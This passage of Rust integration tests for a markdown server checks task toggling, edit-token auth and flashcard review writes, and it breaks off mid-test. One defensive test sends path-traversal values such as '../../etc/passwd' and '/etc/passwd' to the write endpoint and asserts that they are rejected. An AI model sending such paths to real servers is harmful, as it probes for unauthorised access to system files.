    // The stamp is wall-clock, so assert its shape by reading it back with the
    // same parser the index uses rather than by pinning a literal timestamp.
    assert!(
        text.starts_with("- [x] write the report !! @done("),
        "unexpected line: {text}"
    );
    let parsed = mbr::tasks::parse_task_line(&text, 3).expect("still a task");
    assert_eq!(parsed.status, mbr::tasks::TaskStatus::Done);
    assert_eq!(parsed.text, "write the report");
    assert!(parsed.done.is_some() && parsed.done_has_time);

    // Exactly that line changed; every other byte of the file is where it was.
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        format!("# Notes\n\n{text}\n- [ ] second\n")
    );

    // Reopening it removes the stamp again, restoring the original file.
    let reopen = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 3, "expected": text, "to": "open",
        }),
    )
    .await;
    assert_eq!(reopen.status(), 200);
    assert_eq!(std::fs::read_to_string(&file).unwrap(), TOGGLE_SOURCE);
}

/// A line written in the Obsidian Tasks emoji format is stamped `✅ <date>`,
/// not `@done(...)`, so mbr never writes a foreign notation into a vault the
/// plugin manages — and reopening removes the emoji stamp again.
#[tokio::test]
async fn test_task_toggle_stamps_an_emoji_line_in_its_own_notation() {
    const SOURCE: &str = "# Notes\n\n- [ ] file taxes ⏫ 📅 2026-10-31\n";
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 3,
            "expected": "- [ ] file taxes ⏫ 📅 2026-10-31", "to": "done",
        }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON response");
    let text = json["text"].as_str().expect("text").to_string();

    let (head, date) = text
        .rsplit_once(" ✅ ")
        .unwrap_or_else(|| panic!("no emoji stamp in {text}"));
    assert_eq!(head, "- [x] file taxes ⏫ 📅 2026-10-31");
    assert!(
        mbr::dates::parse_ymd(date).is_some(),
        "stamp is a bare date: {text}"
    );
    assert!(!text.contains("@done"), "{text}");
    let parsed = mbr::tasks::parse_task_line(&text, 3).expect("still a task");
    assert_eq!(parsed.text, "file taxes");
    assert!(parsed.done.is_some() && !parsed.done_has_time);
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        format!("# Notes\n\n{text}\n")
    );

    let reopen = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 3, "expected": text, "to": "open",
        }),
    )
    .await;
    assert_eq!(reopen.status(), 200);
    assert_eq!(std::fs::read_to_string(&file).unwrap(), SOURCE);
}

#[tokio::test]
async fn test_task_toggle_without_stamping_rewrites_only_the_marker() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    let resp = edit_post(&server, "/.mbr/task", toggle_body("done")).await;
    assert_eq!(resp.status(), 200);
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        "# Notes\n\n- [x] write the report !!\n- [ ] second\n"
    );
}

#[tokio::test]
async fn test_task_toggle_preserves_crlf_line_endings() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", "- [ ] windows task\r\n- [ ] second\r\n");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 1,
            "expected": "- [ ] windows task", "to": "canceled",
        }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        "- [-] windows task\r\n- [ ] second\r\n",
        "a CRLF file must stay a CRLF file"
    );
}

#[tokio::test]
async fn test_task_toggle_stale_expected_returns_409() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Somebody edited that very line since the page was rendered.
    let edited = "# Notes\n\n- [ ] write the report tomorrow !!\n- [ ] second\n";
    std::fs::write(&file, edited).expect("rewrite");

    let resp = edit_post(&server, "/.mbr/task", toggle_body("done")).await;
    assert_eq!(resp.status(), 409, "a changed line must be 409");
    let message = resp.text().await.expect("body");
    assert!(
        message.contains("changed on disk"),
        "the 409 should say why: {message}"
    );
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        edited,
        "a rejected toggle must not touch the file"
    );
}

/// The `markdown_source_hash` a rendered page carries in `window.frontmatter`.
fn page_source_hash(html: &str) -> String {
    let key = "\"markdown_source_hash\":\"";
    let at = html
        .find(key)
        .unwrap_or_else(|| panic!("no markdown_source_hash on the page: {html}"));
    let rest = &html[at + key.len()..];
    rest[..rest.find('"').expect("closing quote")].to_string()
}

#[tokio::test]
async fn test_page_carries_the_fingerprint_of_the_source_it_rendered() {
    let repo = TestRepo::new();
    repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let html = server.get_text("/notes/").await;
    assert_eq!(
        page_source_hash(&html),
        mbr::edit_auth::content_hash(TOGGLE_SOURCE.as_bytes()),
        "the page's fingerprint is the one `/.mbr/raw` and the write endpoints use"
    );
}

/// The data-loss scenario `base_hash` exists for: the page is rendered, the
/// note gains lines above its tasks elsewhere, and a click aims at the line
/// number the page knows. The line there now reads exactly like the one
/// clicked — `expected` matches — but it is a different task.
#[tokio::test]
async fn test_task_toggle_from_a_page_rendered_before_an_external_edit_returns_409() {
    let repo = TestRepo::new();
    let original = "# Calls\n\n- [ ] call back\n- [ ] call back\n";
    let file = repo.create_markdown("calls.md", original);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let html = server.get_text("/calls/").await;
    let rendered = page_source_hash(&html);
    assert!(html.contains("id=\"mbr-task-3\""), "{html}");

    // Elsewhere: a task inserted above. Line 3 still reads `- [ ] call back`.
    let edited = "# Calls\n\n- [ ] call back\n- [ ] call back\n- [ ] call back\n";
    std::fs::write(&file, edited).expect("rewrite");

    let body = serde_json::json!({
        "path": "calls.md", "line": 3, "expected": "- [ ] call back", "to": "done",
        "base_hash": rendered,
    });
    let resp = edit_post(&server, "/.mbr/task", body).await;
    assert_eq!(resp.status(), 409, "a stale page must not toggle anything");
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        edited,
        "a rejected toggle must not touch the file"
    );
}

#[tokio::test]
async fn test_task_toggle_base_hash_chains_and_absent_keeps_line_check() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    // A matching hash writes, and the response names the new version.
    let mut body = toggle_body("done");
    body["base_hash"] = serde_json::json!(mbr::edit_auth::content_hash(TOGGLE_SOURCE.as_bytes()));
    let resp = edit_post(&server, "/.mbr/task", body).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON");
    let written = std::fs::read_to_string(&file).unwrap();
    assert_eq!(
        json["hash"],
        serde_json::json!(mbr::edit_auth::content_hash(written.as_bytes()))
    );

    // The old version is now stale, even though line 4 is untouched.
    let stale = serde_json::json!({
        "path": "notes.md", "line": 4, "expected": "- [ ] second", "to": "done",
        "base_hash": mbr::edit_auth::content_hash(TOGGLE_SOURCE.as_bytes()),
    });
    assert_eq!(edit_post(&server, "/.mbr/task", stale).await.status(), 409);
    assert_eq!(std::fs::read_to_string(&file).unwrap(), written);

    // The returned one chains.
    let chained = serde_json::json!({
        "path": "notes.md", "line": 4, "expected": "- [ ] second", "to": "done",
        "base_hash": json["hash"],
    });
    assert_eq!(
        edit_post(&server, "/.mbr/task", chained).await.status(),
        200
    );

    // No hash at all: only the line is checked, as before.
    let unhashed = serde_json::json!({
        "path": "notes.md", "line": 4, "expected": "- [x] second", "to": "open",
    });
    assert_eq!(
        edit_post(&server, "/.mbr/task", unhashed).await.status(),
        200
    );
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        "# Notes\n\n- [x] write the report !!\n- [ ] second\n"
    );
}

#[tokio::test]
async fn test_task_toggle_rejects_a_line_that_is_not_a_task() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Line 1 is the heading, and matches `expected` exactly — it is simply not
    // a task, which is a different failure from a stale line.
    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 1, "expected": "# Notes", "to": "done",
        }),
    )
    .await;
    assert_eq!(resp.status(), 400, "a non-task line must be 400");

    // As is a line past the end of the file.
    let past_end = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 99, "expected": "", "to": "done",
        }),
    )
    .await;
    assert_eq!(past_end.status(), 400, "a missing line must be 400");
    assert_eq!(std::fs::read_to_string(&file).unwrap(), TOGGLE_SOURCE);
}

/// A marker is read-only, and that is enforced at the endpoint rather than in
/// the panel: `patch_task_line` goes through the checkbox grammar, which never
/// matches a marker line, so there is no request that can write one.
#[tokio::test]
async fn test_task_toggle_rejects_a_marker_line() {
    const SOURCE: &str = "# Notes\n\nThe market fell 10% (source: TK).\n- [ ] real task\n";
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // The marker really is listed, so this is the line a panel would send.
    let listed = tasks_query(&server, r#"{"include": "markers"}"#).await;
    let hit = &listed["groups"][0]["tasks"][0];
    assert_eq!(hit["kind"], "marker");
    assert_eq!(hit["line"], 3);

    // `expected` matches the file byte for byte: the only thing wrong with the
    // request is that line 3 is not a task.
    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": hit["path"],
            "line": hit["line"],
            "expected": "The market fell 10% (source: TK).",
            "to": "done",
        }),
    )
    .await;
    assert_eq!(resp.status(), 400, "a marker line must be 400");
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        SOURCE,
        "a rejected toggle must not touch the file"
    );
}

#[tokio::test]
async fn test_task_toggle_rejects_paths_outside_the_root() {
    let repo = TestRepo::new();
    repo.create_markdown("notes.md", TOGGLE_SOURCE);
    repo.create_static_file("data.txt", b"- [ ] not markdown\n");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    for path in [
        "../escape.md",
        "../../etc/passwd",
        "/etc/passwd",
        "missing.md",
        "data.txt",
    ] {
        let resp = edit_post(
            &server,
            "/.mbr/task",
            serde_json::json!({
                "path": path, "line": 1, "expected": "- [ ] x", "to": "done",
            }),
        )
        .await;
        assert!(
            resp.status() == 404 || resp.status() == 400,
            "toggling {path} must be rejected, got {}",
            resp.status()
        );
    }
}

/// The panel that sent a toggle re-queries immediately, long before the
/// watcher's debounce elapses, so the handler has to invalidate the index
/// itself.
#[tokio::test]
async fn test_task_toggle_is_reflected_by_the_task_index() {
    let repo = TestRepo::new();
    repo.create_markdown("notes.md", "- [ ] toggle me\n- [ ] leave me\n");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Build the index first: this is the "already built" path, where a stale
    // entry would otherwise survive.
    let before = tasks_query(&server, "{}").await;
    assert_eq!(task_texts(&before), vec!["toggle me", "leave me"]);

    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "notes.md", "line": 1,
            "expected": "- [ ] toggle me", "to": "done",
        }),
    )
    .await;
    assert_eq!(resp.status(), 200);

    // Default view is incomplete-only, so the completed task drops out at once.
    let after = tasks_query(&server, "{}").await;
    assert_eq!(task_texts(&after), vec!["leave me"]);

    // ...and it really is done, stamp and all, in the everything view.
    let all = tasks_query(&server, r#"{"statuses": ["open", "done", "canceled"]}"#).await;
    let toggled = &all["groups"][0]["tasks"][0];
    assert_eq!(toggled["text"], "toggle me");
    assert_eq!(toggled["status"], "done");
    assert!(
        !toggled["done"].is_null(),
        "the @done stamp should be indexed: {toggled}"
    );
    assert_eq!(all["groups"][0]["done"], 1);
    assert_eq!(all["groups"][0]["total"], 2);
}

#[tokio::test]
async fn test_task_query_path_round_trips_into_a_toggle() {
    // `docs/index.md` is served at `/docs/`, so a client that rebuilt the file
    // path out of `url_path` would send `docs.md` and get a 404. This is the
    // pairing that makes `TaskHit::path` worth putting on the wire.
    let repo = TestRepo::new();
    let file = repo.create_markdown("docs/index.md", "- [ ] indexed task\n");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, "{}").await;
    let hit = &body["groups"][0]["tasks"][0];
    assert_eq!(hit["url_path"], "/docs/", "the URL hides the file name");
    assert_eq!(hit["path"], "docs/index.md");

    let resp = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": hit["path"],
            "line": hit["line"],
            "expected": "- [ ] indexed task",
            "to": "done",
        }),
    )
    .await;
    assert_eq!(
        resp.status(),
        200,
        "the path a query reports must be the one the toggle accepts"
    );
    assert!(
        std::fs::read_to_string(&file)
            .unwrap()
            .starts_with("- [x] indexed task"),
        "the toggle should have landed on the indexed file"
    );
}

#[tokio::test]
async fn test_head_config_includes_tasks_enabled() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\nBody.");

    // Markdown pages, section pages and the home page all need the flag, since
    // the task panel is reachable from every one of them.
    let server = TestServer::start(&repo).await;
    for path in ["/readme/", "/"] {
        assert_html_contains(&server.get_text(path).await, "\"tasksEnabled\": true");
    }

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.tasks_enabled = false;
    })
    .await;
    for path in ["/readme/", "/"] {
        assert_html_contains(&server.get_text(path).await, "\"tasksEnabled\": false");
    }
}

// ============================================================================
// data-mbr-line (review anchors)
// ============================================================================

#[tokio::test]
async fn test_served_markdown_carries_data_mbr_line() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "notes.md",
        concat!(
            "# Heading\n\n",        // 1
            "First paragraph.\n\n", // 3
            "- an item\n\n",        // 5
            "> a quote\n\n",        // 7
            "Last paragraph.\n",    // 9
        ),
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/notes/").await;

    // Our attribute precedes the generated heading id, so a parser prefers ours.
    assert_html_contains(&html, r#"<h1 data-mbr-line="1" id="heading">"#);
    assert_html_contains(&html, r#"<p data-mbr-line="3">First paragraph.</p>"#);
    assert_html_contains(&html, r#"<li data-mbr-line="5">"#);
    assert_html_contains(&html, r#"<blockquote data-mbr-line="7">"#);
    assert_html_contains(&html, r#"<p data-mbr-line="9">Last paragraph.</p>"#);
    // The excluded tags stay bare.
    assert_html_contains(&html, "<ul>");
}

#[tokio::test]
async fn test_review_disabled_removes_data_mbr_line() {
    let repo = TestRepo::new();
    repo.create_markdown("notes.md", "# Heading\n\nFirst paragraph.\n");

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.review_enabled = false;
    })
    .await;
    let html = server.get_text("/notes/").await;

    // The attribute form, not the bare name: `_head.html`'s comment block
    // mentions `data-mbr-line` in prose on every page.
    assert!(
        !html.contains("data-mbr-line=\""),
        "review_enabled = false must emit no anchors: {html}"
    );
    // …and the page still renders, with the heading id untouched.
    assert_html_contains(&html, r#"<h1 id="heading">Heading</h1>"#);
}

#[tokio::test]
async fn test_head_config_includes_review_enabled() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\nBody.");

    let server = TestServer::start(&repo).await;
    for path in ["/readme/", "/"] {
        assert_html_contains(&server.get_text(path).await, "\"reviewEnabled\": true");
    }

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.review_enabled = false;
    })
    .await;
    for path in ["/readme/", "/"] {
        assert_html_contains(&server.get_text(path).await, "\"reviewEnabled\": false");
    }
}

/// A ```chat block renders as bubbles, and the links in its bodies get the same
/// trailing-slash transform as links anywhere else on the page — they are
/// spliced into the page's event stream, not rendered on the side.
#[tokio::test]
async fn test_chat_block_renders_bubbles_with_transformed_links() {
    let repo = TestRepo::new();
    repo.create_markdown("notes/other.md", "# Other\n");
    repo.create_markdown(
        "notes/chat.md",
        "# Chat\n\n```chat\n> Bob\n{{Alice|See [the other note](other.md)|9:00}}\n{{Bob|And [[other]] too|}}\n```\n",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/notes/chat/").await;

    assert_html_contains(&html, "<div class=\"mbr-chat\"");
    assert_html_contains(&html, "<div class=\"mbr-chat-name\">Alice</div>");
    assert_html_contains(&html, "mbr-chat-msg mbr-chat-right");
    assert_html_contains(&html, "<a href=\"../other/\">the other note</a>");
    assert_html_contains(&html, "<a href=\"../other/\">other</a>");
    assert!(
        !html.contains("{{Alice"),
        "the fence must not survive: {html}"
    );

    let css = server.get_text("/.mbr/theme.css").await;
    assert!(
        css.contains(".mbr-chat-msg"),
        "chat styles ship in theme.css"
    );
}

/// Two toggles of different lines in one file, in flight at once, must both
/// land: each handler reads, patches and renames the whole file, so without
/// per-file serialization the second rename silently drops the first change
/// (and with a shared temp-file name, one of them fails outright).
#[tokio::test]
async fn test_concurrent_task_toggles_on_one_file_both_land() {
    const SOURCE: &str = "- [ ] alpha\n- [ ] beta\n- [ ] gamma\n- [ ] delta\n";
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", SOURCE);
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    let body = |line: u32, text: &str, to: &str| {
        serde_json::json!({
            "path": "notes.md", "line": line,
            "expected": format!("- [{}] {text}", if to == "done" { ' ' } else { 'x' }),
            "to": to,
        })
    };
    let names = ["alpha", "beta", "gamma", "delta"];
    // Several rounds, every line at once, to give a race room to show.
    for (round, to) in ["done", "open", "done", "open", "done"]
        .into_iter()
        .enumerate()
    {
        let (a, b, c, d) = tokio::join!(
            edit_post(&server, "/.mbr/task", body(1, names[0], to)),
            edit_post(&server, "/.mbr/task", body(2, names[1], to)),
            edit_post(&server, "/.mbr/task", body(3, names[2], to)),
            edit_post(&server, "/.mbr/task", body(4, names[3], to)),
        );
        for (i, resp) in [a, b, c, d].into_iter().enumerate() {
            assert_eq!(resp.status(), 200, "round {round}, line {}", i + 1);
        }
        let mark = if to == "done" { 'x' } else { ' ' };
        let want: String = names
            .iter()
            .map(|name| format!("- [{mark}] {name}\n"))
            .collect();
        assert_eq!(
            std::fs::read_to_string(&file).unwrap(),
            want,
            "round {round}: every toggle must survive"
        );
    }
    // No temp file is left beside the note.
    let leftovers: Vec<_> = std::fs::read_dir(file.parent().unwrap())
        .unwrap()
        .filter_map(|e| e.ok()?.file_name().into_string().ok())
        .filter(|name| name.ends_with(".mbr-tmp"))
        .collect();
    assert!(leftovers.is_empty(), "{leftovers:?}");
}

/// A rename replaces the file, so the write must carry the original
/// permissions over rather than leave a private note world-readable.
#[cfg(unix)]
#[tokio::test]
async fn test_task_toggle_preserves_file_permissions() {
    use std::os::unix::fs::PermissionsExt;
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(&server, "/.mbr/task", toggle_body("done")).await;
    assert_eq!(resp.status(), 200);
    assert_ne!(std::fs::read_to_string(&file).unwrap(), TOGGLE_SOURCE);
    let mode = std::fs::metadata(&file).unwrap().permissions().mode();
    assert_eq!(mode & 0o777, 0o600, "mode after toggle: {mode:o}");
}

// ============================================================================
// Flashcard review (`POST /.mbr/flashcard-review`)
// ============================================================================

/// A two-card deck: the first card has no history yet, the second has one.
const DECK_SOURCE: &str = concat!(
    "---\n",
    "type: flashcard\n",
    "---\n",
    "\n",
    "Capital of France?\n",
    ": Paris.\n",
    "\n",
    "Capital of Italy?\n",
    ": Rome.\n",
    ": ___Review History___\n",
    "  * 2026-10-01 08:00 - Good\n",
);

fn review_body(line: u32, expected: &str, rating: &str) -> serde_json::Value {
    serde_json::json!({
        "path": "deck.md", "line": line, "expected": expected, "rating": rating,
        "at": reviewer_clock(0),
    })
}

/// The wall-clock time, as the deck sends it, of a reviewer `offset_hours`
/// east of UTC.
fn reviewer_clock(offset_hours: i64) -> String {
    (jiff::Timestamp::now() + jiff::SignedDuration::from_hours(offset_hours))
        .strftime("%Y-%m-%d %H:%M")
        .to_string()
}

/// Every `data-mbr-line` on a `<dt>` in `html`, in document order.
fn dt_lines(html: &str) -> Vec<u32> {
    html.match_indices("<dt data-mbr-line=\"")
        .map(|(at, prefix)| {
            let rest = &html[at + prefix.len()..];
            rest[..rest.find('"').expect("closing quote")]
                .parse()
                .expect("numeric line")
        })
        .collect()
}

/// A note with carriage-return-only line endings cannot be addressed by line
/// (every card and task is "line 1"), so both line-addressed writes refuse it
/// with a `422` whose JSON `reason` the client turns into "convert the line
/// endings" — not the `409` it would read as "changed elsewhere, reload?",
/// which cannot help. Nothing is written.
#[tokio::test]
async fn test_line_addressed_writes_refuse_lone_carriage_returns_with_a_reason() {
    const CR_DECK: &str = "Q1?\r: A1.\r\rQ2?\r: A2.\r";
    const CR_TASKS: &str = "- [ ] a\r- [ ] b\r";
    let repo = TestRepo::new();
    let deck = repo.create_markdown("deck.md", CR_DECK);
    let tasks = repo.create_markdown("tasks.md", CR_TASKS);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let review = edit_post(
        &server,
        "/.mbr/flashcard-review",
        review_body(1, "Q1?", "good"),
    )
    .await;
    let toggle = edit_post(
        &server,
        "/.mbr/task",
        serde_json::json!({
            "path": "tasks.md", "line": 1, "expected": "- [ ] a\r- [ ] b", "to": "done",
        }),
    )
    .await;
    for resp in [review, toggle] {
        assert_eq!(resp.status(), 422);
        let json: serde_json::Value = resp.json().await.expect("JSON body");
        assert_eq!(json["reason"], "lone_carriage_return");
        assert!(
            json["error"]
                .as_str()
                .is_some_and(|e| e.contains("line endings"))
        );
    }
    assert_eq!(std::fs::read_to_string(&deck).unwrap(), CR_DECK);
    assert_eq!(std::fs::read_to_string(&tasks).unwrap(), CR_TASKS);
}

#[tokio::test]
async fn test_flashcard_review_disabled_returns_403() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/flashcard-review",
        review_body(5, "Capital of France?", "good"),
    )
    .await;
    assert_eq!(resp.status(), 403);
    assert_eq!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);
}

/// A token-protected server must refuse a review without (or with a wrong)
/// token, even from loopback and even for an otherwise valid body, and leave
/// the deck untouched; the token holder's identical request is accepted.
#[tokio::test]
async fn test_flashcard_review_requires_the_edit_token_when_configured() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    let body = review_body(5, "Capital of France?", "good");
    let no_token = edit_post(&server, "/.mbr/flashcard-review", body.clone()).await;
    assert_eq!(no_token.status(), 401, "missing token must be 401");

    let wrong = server
        .client
        .post(server.url("/.mbr/flashcard-review"))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/json")
        .header("Authorization", "Bearer nope")
        .body(body.to_string())
        .send()
        .await
        .unwrap();
    assert_eq!(wrong.status(), 401, "wrong token must be 401");
    assert_eq!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);

    let ok = server
        .client
        .post(server.url("/.mbr/flashcard-review"))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/json")
        .header("Authorization", "Bearer s3cret-token")
        .body(body.to_string())
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), 200, "valid token must be accepted");
    assert_ne!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);
}

/// The whole loop the overlay runs: read the term's line from the rendered
/// `<dt>`, send it back with the file's text for that line, and get a history
/// entry written under exactly that card.
#[tokio::test]
async fn test_flashcard_review_round_trip_from_rendered_dt_lines() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let html = server.get_text("/deck/").await;
    assert!(
        html.contains("class=\"flashcard"),
        "type: flashcard body class"
    );
    let lines = dt_lines(&html);
    assert_eq!(lines, vec![5, 8], "the terms' file lines: {html}");

    // First review of the first card creates its history definition. The
    // entry is stamped with the *reviewer's* clock — here UTC+13, which is
    // nobody's server time zone in CI — not the server's.
    let reviewer_at = reviewer_clock(13);
    let mut body = review_body(lines[0], "Capital of France?", "again");
    body["at"] = serde_json::json!(reviewer_at);
    let resp = edit_post(&server, "/.mbr/flashcard-review", body).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON");
    let entry = json["entry"].as_str().expect("entry").to_string();
    assert_eq!(entry, format!("{reviewer_at} - Again"));
    assert_eq!(json["inserted_at"], 7);
    assert_eq!(json["line"], 8);
    assert_eq!(
        json["inserted"],
        serde_json::json!([": ___Review History___", format!("  * {entry}")])
    );
    let after_first = std::fs::read_to_string(&file).unwrap();
    assert_eq!(
        after_first,
        DECK_SOURCE.replace(
            ": Paris.\n",
            &format!(": Paris.\n: ___Review History___\n  * {entry}\n")
        )
    );

    // The second card moved down two lines; the re-rendered page says so, and
    // a review addressed there lands in its existing history.
    let html = server.get_text("/deck/").await;
    assert_eq!(dt_lines(&html), vec![5, 10]);
    let resp = edit_post(
        &server,
        "/.mbr/flashcard-review",
        review_body(10, "Capital of Italy?", "easy"),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON");
    let second = json["entry"].as_str().expect("entry").to_string();
    assert_eq!(
        json["inserted"],
        serde_json::json!([format!("  * {second}")])
    );
    assert_eq!(json["line"], 14);
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        format!("{after_first}  * {second}\n")
    );
}

/// One card of a real ham-radio deck: a bold question paragraph, then the
/// choices as a multi-line term, answers including a blockquote, and a
/// `Memory aids:` answer with a 2-space indented `  * ` bullet. `{history}` is
/// the tail after that bullet.
fn ham_card(n: u32, history: &str) -> String {
    format!(
        concat!(
            "**T1-A{n:02}: Who selects a Frequency Coordinator?**\n",
            "\n",
            "A. The FCC Office of Spectrum Management and Coordination Policy\n",
            "B. The local chapter of the Office of National Council of Independent Frequency Coordinators\n",
            "C. Amateur operators in a local or regional area whose stations are eligible to be repeater or auxiliary stations\n",
            "D. The FCC Regional Field Office\n",
            ": **C.** Amateur operators in a local or regional area whose stations are eligible to be repeater or auxiliary stations\n",
            ": **47 CFR 97.3(a)(22):**\n",
            ": > **Frequency coordinator.** An entity, ***recognized in a local or regional area by amateur operators whose stations are eligible to be auxiliary or repeater stations,*** that recommends transmit/receive channels and associated operating and technical parameters for such stations in order to avoid or minimize potential interference.\n",
            ": Frequency coordinators are amateur radio operators who are recognized by other local or regional amateurs (particularly those who operate repeaters or auxiliary stations). They recommend which transmit/receive channels and what operating and technical parameters should be used so repeaters don't interfere with one another.\n",
            ": Memory aids:\n",
            "  * Remember: \"Frequency coordinator\" = someone recognized by local/regional amateur operators (not an FCC office).\n",
            "{history}",
        ),
        n = n,
        history = history,
    )
}

/// The user's deck shape through the endpoint, five reviews across two cards
/// (one with history, one without), each addressed by the `<dt>` line the
/// re-rendered page reports: the file on disk is the original plus exactly
/// the history lines, every `  * ` bullet keeps its indent, no blank line
/// appears before a bullet, and the page keeps every bullet inside the `<dl>`.
#[tokio::test]
async fn test_flashcard_review_preserves_indented_definition_bullets() {
    const TERM: &str = "A. The FCC Office of Spectrum Management and Coordination Policy";
    let header = "---\ntype: flashcard\n---\n\n";
    let mut cards = [
        ham_card(9, ": ___Review History___\n  * 2026-10-07 14:53 - Good\n"),
        ham_card(10, ""),
    ];
    let source = format!("{header}{}", cards.join("\n"));
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", &source);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    for (card, rating) in [
        (0, "good"),
        (1, "again"),
        (1, "hard"),
        (0, "easy"),
        (1, "good"),
    ] {
        let html = server.get_text("/deck/").await;
        let lines = dt_lines(&html);
        assert_eq!(lines.len(), 2, "{html}");
        let resp = edit_post(
            &server,
            "/.mbr/flashcard-review",
            review_body(lines[card], TERM, rating),
        )
        .await;
        assert_eq!(resp.status(), 200);
        let json: serde_json::Value = resp.json().await.expect("JSON");
        let entry = json["entry"].as_str().expect("entry");
        if !cards[card].contains("Review History") {
            cards[card].push_str(": ___Review History___\n");
        }
        cards[card].push_str(&format!("  * {entry}\n"));

        let on_disk = std::fs::read_to_string(&file).unwrap();
        assert_eq!(on_disk, format!("{header}{}", cards.join("\n")));
        assert!(!on_disk.contains("\n\n  *"), "{on_disk}");
        assert!(!on_disk.contains("\n* "), "a bullet outdented: {on_disk}");
    }

    let html = server.get_text("/deck/").await;
